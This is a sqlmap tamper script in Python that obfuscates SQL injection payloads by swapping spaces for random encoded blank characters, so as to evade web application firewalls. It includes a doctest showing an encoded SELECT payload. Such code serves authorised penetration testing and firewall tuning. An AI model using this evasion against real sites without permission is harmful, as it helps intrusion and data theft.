#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import random

from lib.core.common import splitOriginalValue
from lib.core.compat import xrange
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.LOW

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Replaces space character (' ') with a random blank character from a valid set of alternate characters

    Tested against:
        * Microsoft SQL Server 2005
        * MySQL 4, 5.0 and 5.5
        * Oracle 10g
        * PostgreSQL 8.3, 8.4, 9.0

    Notes:
        * Useful to bypass several web application firewalls

    >>> random.seed(0)
    >>> tamper('SELECT id FROM users')
    'SELECT%0Did%0CFROM%0Ausers'
    """

    prefix, payload = splitOriginalValue(payload)
    if prefix:
        return prefix + tamper(payload, **kwargs)

    # ASCII table:
    #   TAB     09      horizontal TAB
    #   LF      0A      new line
    #   FF      0C      new page
    #   CR      0D      carriage return
    blanks = ("%09", "%0A", "%0C", "%0D")
    retVal = payload

    if payload:
        retVal = ""
        quote, doublequote, firstspace = False, None, False

        for i in xrange(len(payload)):
            if not (quote or doublequote) and (payload[i] == '#' or payload[i:i + 3] == '-- '):
                blanks = [_ for _ in blanks if _ not in ("%0A", "%0D")]      # Note: new line would prematurely end the comment

            if not firstspace:
                if payload[i].isspace():
                    firstspace = True
                    retVal += random.choice(blanks)
                    continue

            elif payload[i] == '\'' and not doublequote and (i == 0 or payload[i - 1] != '\\'):
                quote = not quote

            elif payload[i] in (doublequote or "\"`[") and not quote and (i == 0 or payload[i - 1] != '\\'):
                doublequote = None if doublequote else payload[i].replace('[', ']')

            elif payload[i] == ' ' and not doublequote and not quote:
                retVal += random.choice(blanks)
                continue

            retVal += payload[i]

    return retVal
